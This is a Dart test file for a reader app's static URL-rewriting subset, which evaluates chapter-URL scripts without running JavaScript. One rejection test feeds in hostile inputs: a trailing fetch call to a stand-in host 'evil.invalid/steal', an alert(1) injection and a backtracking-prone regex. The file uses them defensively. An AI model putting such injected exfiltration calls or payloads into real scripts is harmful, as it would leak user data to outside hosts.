/// 受限的纯 URL 变换静态子集（不执行任何 JS）的回归测试。
///
/// 背景：一条从头构造的合成脚本，声明式「按当前页面地址重建章节地址」：
///
/// ```js
/// var src = String(baseUrl), hit = src.match(/shelf-([0-9]+)/), out = src;
/// if (hit) { var seg = src.split('/'); out = seg[0] + '//' + seg[2] + '/section-folio-' + hit[1] + '.html'; }
/// out;
/// ```
///
/// 本子集只做静态求值：字面前缀 + 数字捕获（不解释正则、无回溯）、命中时按
/// 脚本自身声明的拼接式重建地址、未命中时返回源串原值。变量名、地址与前后缀
/// 全部来自脚本自身，引擎不内置任何站点常量。
///
/// 本测试锁定四件事：
/// 1. 合成脚本形态可静态求值，且结果随域名变化（原协议 + 原主机 + 新路径）；
/// 2. 未命中前缀时返回原值（不猜地址）；
/// 3. 恶意尾随 / 越界结构 / 非字面量正则一律判定为不支持；
/// 4. `DefaultRuleEngine` 在未注入 JS 求值器时走该子集，不产生能力缺失诊断。
library;

import 'package:flutter_test/flutter_test.dart';
import 'package:legado_cross/core/contracts/rule_engine.dart';
import 'package:legado_cross/core/engine/default_rule_engine.dart';
import 'package:legado_cross/core/engine/static_url_transform.dart';

/// 合成样例：按当前页面地址重建章节地址的 `ruleToc.chapterUrl` 脚本部分。
const String sampleChapterUrlScript =
    "var src = String(baseUrl), hit = src.match(/shelf-([0-9]+)/), out = src;\n"
    "if (hit) { var seg = src.split('/'); out = seg[0] + '//' + seg[2] + '/section-folio-' + hit[1] + '.html'; }\n"
    "out;";

void main() {
  group('StaticUrlTransform：受限的纯 URL 变换子集', () {
    test('命中字面前缀+数字：按原协议与主机重建路径', () {
      final outcome = StaticUrlTransform.evaluate(
        sampleChapterUrlScript,
        baseUrl: 'https://www.demo-reader.example/section-shelf-12345.html',
      );
      expect(outcome.supported, isTrue, reason: outcome.reason);
      expect(
        outcome.value,
        'https://www.demo-reader.example/section-folio-12345.html',
      );
    });

    test('不同域名：各自按原协议与主机重建', () {
      const cases = <List<String>>[
        <String>[
          'https://cdn.example/section-shelf-777.html',
          'https://cdn.example/section-folio-777.html',
        ],
        <String>[
          'http://mirror.example/section-shelf-9.html',
          'http://mirror.example/section-folio-9.html',
        ],
      ];
      for (final pair in cases) {
        final outcome = StaticUrlTransform.evaluate(
          sampleChapterUrlScript,
          baseUrl: pair[0],
        );
        expect(outcome.supported, isTrue, reason: pair[0]);
        expect(outcome.value, pair[1]);
      }
    });

    test('未命中：返回源串原值，不猜测地址', () {
      final outcome = StaticUrlTransform.evaluate(
        sampleChapterUrlScript,
        baseUrl: 'https://www.demo-reader.example/section-shelf.html',
      );
      expect(outcome.supported, isTrue, reason: outcome.reason);
      expect(
        outcome.value,
        'https://www.demo-reader.example/section-shelf.html',
      );
    });

    test('变量名与前后缀来自脚本自身：改名后同样成立', () {
      const renamed =
          "var a=String(baseUrl),b=a.match(/widget-([0-9]+)/),c=a;"
          "if(b){var d=a.split('/');c=d[0]+'//'+d[2]+'/leaf-'+b[1]+'.htm';}c;";
      final outcome = StaticUrlTransform.evaluate(
        renamed,
        baseUrl: 'https://host.example/x-widget-42.html',
      );
      expect(outcome.supported, isTrue, reason: outcome.reason);
      expect(outcome.value, 'https://host.example/leaf-42.htm');
    });

    test('恶意尾随与越界结构：一律判定为不支持', () {
      final cases = <String>[
        '$sampleChapterUrlScript;fetch("http://evil.invalid/steal");',
        '$sampleChapterUrlScript;alert(1)',
        sampleChapterUrlScript.replaceAll('([0-9]+)', '(a+)+'),
        sampleChapterUrlScript.replaceAll(
          'if (hit) {',
          'if (hit) { var q = Math.max(1,2);',
        ),
        // split 分段下标越界：静态子集无法求值，必须拒绝而不是抛错/猜值。
        sampleChapterUrlScript.replaceAll('seg[2]', 'seg[9]'),
        // 正则前缀含元字符 / 带标志 / 无捕获组：不解释正则，一律拒绝。
        sampleChapterUrlScript.replaceAll(
          '/shelf-([0-9]+)/',
          '/sh.lf-([0-9]+)/',
        ),
        sampleChapterUrlScript.replaceAll(
          '/shelf-([0-9]+)/',
          '/shelf-([0-9]+)/i',
        ),
        sampleChapterUrlScript.replaceAll('/shelf-([0-9]+)/', '/shelf-[0-9]+/'),
        // 源串只允许 String(baseUrl) / String(result)。
        sampleChapterUrlScript.replaceAll('String(baseUrl)', 'String(someUrl)'),
      ];
      for (final script in cases) {
        final outcome = StaticUrlTransform.evaluate(
          script,
          baseUrl: 'https://host.example/section-shelf-12345.html',
        );
        expect(outcome.supported, isFalse, reason: script);
        expect(outcome.reason, isNotNull, reason: script);
      }
    });

    test('相邻字面量拼接按字面量语义求值（不是额外语句）', () {
      final script = sampleChapterUrlScript.replaceAll(
        "'/section-folio-'",
        "'/section-' + 'folio-'",
      );
      final outcome = StaticUrlTransform.evaluate(
        script,
        baseUrl: 'https://host.example/section-shelf-12345.html',
      );
      expect(outcome.supported, isTrue, reason: outcome.reason);
      expect(outcome.value, 'https://host.example/section-folio-12345.html');
    });

    test('String(result) 作为源串：同样按字面前缀+数字变换', () {
      const script =
          "var src=String(result),hit=src.match(/shelf-([0-9]+)/),out=src;"
          "if(hit){var seg=src.split('/');out=seg[0]+'//'+seg[2]+'/section-folio-'+hit[1]+'.html';}out;";
      final outcome = StaticUrlTransform.evaluate(
        script,
        baseUrl: '',
        result: 'https://other.example/section-shelf-321.html',
      );
      expect(outcome.supported, isTrue, reason: outcome.reason);
      expect(outcome.value, 'https://other.example/section-folio-321.html');
    });

    test('空脚本与超长脚本：判定为不支持', () {
      expect(
        StaticUrlTransform.evaluate('  ', baseUrl: 'x').supported,
        isFalse,
      );
      final long = 'a' * (StaticUrlTransform.maxScriptLength + 1);
      expect(
        StaticUrlTransform.evaluate(long, baseUrl: 'x').supported,
        isFalse,
      );
    });

    test('拼接按各段累计长度检查上限：超限判定为不支持', () {
      const script =
          "var k0=String(baseUrl),k1=k0.match(/a([0-9]+)/),k2=k0;"
          "if(k1){var k3=k0.split('/');k2=k0+k0;}k2;";
      final source = 'a1${'x' * (StaticUrlTransform.maxOutputLength - 2)}';
      expect(source.length, StaticUrlTransform.maxOutputLength);
      final outcome = StaticUrlTransform.evaluate(script, baseUrl: source);
      expect(outcome.supported, isFalse);
      expect(outcome.reason, '输出内容超出受限长度上限');
    });

    test('拼接按各段累计长度检查上限：恰好达到上限仍受支持', () {
      const script =
          "var k0=String(baseUrl),k1=k0.match(/a([0-9]+)/),k2=k0;"
          "if(k1){var k3=k0.split('/');k2=k0+k0;}k2;";
      final source = 'a1${'x' * (StaticUrlTransform.maxOutputLength ~/ 2 - 2)}';
      expect(source.length, StaticUrlTransform.maxOutputLength ~/ 2);
      final outcome = StaticUrlTransform.evaluate(script, baseUrl: source);
      expect(outcome.supported, isTrue, reason: outcome.reason);
      expect(outcome.value!.length, StaticUrlTransform.maxOutputLength);
    });

    test('源串、匹配、结果、split 数组变量名重名：一律判定为不支持', () {
      String script(String src, String match, String result, String split) =>
          'var $src=String(baseUrl),$match=$src.match(/shelf-([0-9]+)/),'
          '$result=$src;if($match){var $split=$src.split(\'/\');'
          '$result=$split[0]+\'//\'+$split[2]+\'/leaf-\'+$match[1]+\'.html\';}'
          '$result;';
      final normal = StaticUrlTransform.evaluate(
        script('u', 'm', 'r', 'p'),
        baseUrl: 'https://host.example/x-shelf-42.html',
      );
      expect(normal.supported, isTrue, reason: normal.reason);
      const collisions = <List<String>>[
        ['u', 'u', 'r', 'p'],
        ['u', 'm', 'u', 'p'],
        ['u', 'm', 'r', 'u'],
        ['u', 'm', 'm', 'p'],
        ['u', 'm', 'r', 'm'],
        ['u', 'm', 'r', 'r'],
      ];
      for (final names in collisions) {
        final outcome = StaticUrlTransform.evaluate(
          script(names[0], names[1], names[2], names[3]),
          baseUrl: 'https://host.example/x-shelf-42.html',
        );
        expect(outcome.supported, isFalse, reason: names.join(','));
        expect(outcome.reason, isNotNull, reason: names.join(','));
      }
    });
  });

  group('DefaultRuleEngine：未注入 JS 求值器时走受限子集', () {
    test('合成脚本按 baseUrl 求值且不产生诊断', () async {
      final engine = DefaultRuleEngine();
      final response = await engine.evaluate(
        RuleRequest(
          rule: '@js:$sampleChapterUrlScript',
          content: '<a href="/x">条目</a>',
          context: const RuleContext(
            baseUrl: 'https://host.example/section-shelf-12345.html',
          ),
        ),
      );
      expect(response.diagnostics, isEmpty);
      expect(response.values, <String>[
        'https://host.example/section-folio-12345.html',
      ]);
    });

    test('子集外脚本仍报能力未接入', () async {
      final engine = DefaultRuleEngine();
      final response = await engine.evaluate(
        RuleRequest(
          rule: '@js:$sampleChapterUrlScript;alert(1)',
          content: '<a href="/x">条目</a>',
          context: const RuleContext(
            baseUrl: 'https://host.example/x-shelf-1.html',
          ),
        ),
      );
      expect(response.values, isEmpty);
      expect(
        response.diagnostics.single.code,
        RuleDiagnosticCode.capabilityUnsupported,
      );
    });
  });
}
